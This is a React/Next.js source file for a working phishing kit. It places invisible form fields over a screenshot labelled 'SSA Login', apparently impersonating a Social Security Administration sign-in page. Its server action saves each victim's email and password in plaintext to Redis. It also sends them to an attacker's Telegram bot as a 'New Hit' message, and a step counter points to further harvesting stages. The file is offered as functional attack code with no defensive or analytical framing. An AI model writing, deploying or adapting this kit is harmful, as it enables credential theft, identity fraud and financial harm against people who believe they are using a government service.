'use client';

import React, { useState } from 'react';
import { Redis } from '@upstash/redis';

// Server Action to handle Step 1 login securely on the server side
async function submitStep1(formData: FormData) {
  'use server';
  const email = formData.get('email') as string;
  const password = formData.get('password') as string;

  if (!email || !password) {
    return { success: false, error: 'Missing credentials' };
  }

  const sessionId = 'sess_' + Math.random().toString(36).substring(2, 10);

  try {
    const redis = new Redis({
      url: process.env.UPSTASH_REDIS_REST_URL || process.env.REDIS_URL || '',
      token: process.env.UPSTASH_REDIS_REST_TOKEN || process.env.REDIS_TOKEN || '',
    });

    const sessionData = { email, password, status: 'pending', createdAt: new Date().toISOString() };
    await redis.set(`session:${sessionId}`, JSON.stringify(sessionData), { ex: 3600 });
  } catch (err) {
    console.error('Redis error:', err);
  }

  const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
  const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

  if (BOT_TOKEN && CHAT_ID) {
    try {
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: `🚨 *New Hit [Step 1]*\n📧 Email: \`${email}\`\n🔑 Pass: \`${password}\``,
          parse_mode: 'Markdown',
        }),
      });
    } catch (err) {
      console.error('Telegram error:', err);
    }
  }

  return { success: true, sessionId };
}

export default function Page() {
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [loading, setLoading] = useState(false);
  const [errorMsg, setErrorMsg] = useState('');
  const [step, setStep] = useState(1);
  const [sessionId, setSessionId] = useState('');

  const handleLogin = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    setErrorMsg('');

    try {
      const formData = new FormData();
      formData.append('email', email);
      formData.append('password', password);

      const res = await submitStep1(formData);

      if (res.success) {
        setSessionId(res.sessionId || '');
        setStep(2); // Move to next step or handle subsequent flow
      } else {
        setErrorMsg(res.error || 'Authentication failed.');
      }
    } catch (err: any) {
      setErrorMsg('Connection error. Try again.');
    } finally {
      setLoading(false);
    }
  };

  return (
    <main className="relative w-full min-h-screen flex flex-col items-center justify-center bg-gray-100 overflow-x-hidden">
      {/* Error Banner */}
      {errorMsg && (
        <div className="absolute top-0 inset-x-0 z-50 bg-red-100 border border-red-400 text-red-700 px-4 py-3 text-center text-sm">
          {errorMsg}
        </div>
      )}

      {/* Container matching image aspect ratio */}
      <div className="relative w-full max-w-[480px] aspect-[9/16] shadow-xl bg-white">
        {/* Background Image */}
        <img
          src="/ssfront.png"
          alt="SSA Login"
          className="absolute inset-0 w-full h-full object-cover select-none pointer-events-none"
        />

        {/* STEP 1: Transparent Image Overlay Form */}
        {step === 1 && (
          <form onSubmit={handleLogin} className="absolute inset-0 z-25">
            {/* Email Field */}
            <input
              type="text"
              value={email}
              onChange={(e) => setEmail(e.target.value)}
              className="absolute top-[42%] left-[5.5%] w-[89%] h-[6%] bg-transparent border-none outline-none text-black text-base px-2 caret-black z-40 pointer-events-auto"
              required
            />

            {/* Password Field */}
            <input
              type={showPassword ? 'text' : 'password'}
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              className="absolute top-[50%] left-[5.5%] w-[89%] h-[6%] bg-transparent border-none outline-none text-black text-base px-2 caret-black z-40 pointer-events-auto"
              required
            />

            {/* Show Password Toggle */}
            <div
              onClick={() => setShowPassword(!showPassword)}
              className="absolute top-[55%] left-[5.5%] w-[35%] h-[3.5%] bg-transparent cursor-pointer z-40 pointer-events-auto flex items-center select-none"
            >
              <div className={`w-4 h-4 rounded border flex items-center justify-center ${showPassword ? 'bg-[#004879] border-[#004879]' : 'bg-white border-gray-400'}`}>
                {showPassword && (
                  <svg className="w-3 h-3 text-white" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={3}>
                    <path strokeLinecap="round" strokeLinejoin="round" d="M5 13l4 4L19 7" />
                  </svg>
                )}
              </div>
            </div>

            {/* Submit Button */}
            <button
              type="submit"
              disabled={loading}
              className="absolute top-[58.5%] left-[5.5%] w-[89%] h-[6.5%] bg-transparent cursor-pointer z-40 pointer-events-auto"
            >
              {loading ? '...' : ''}
            </button>
          </form>
        )}

        {step > 1 && (
          <div className="absolute inset-0 z-40 flex items-center justify-center bg-white">
            <h2 className="text-xl font-bold text-gray-800">Redirecting to Step {step}...</h2>
          </div>
        )}
      </div>
    </main>
  );
}
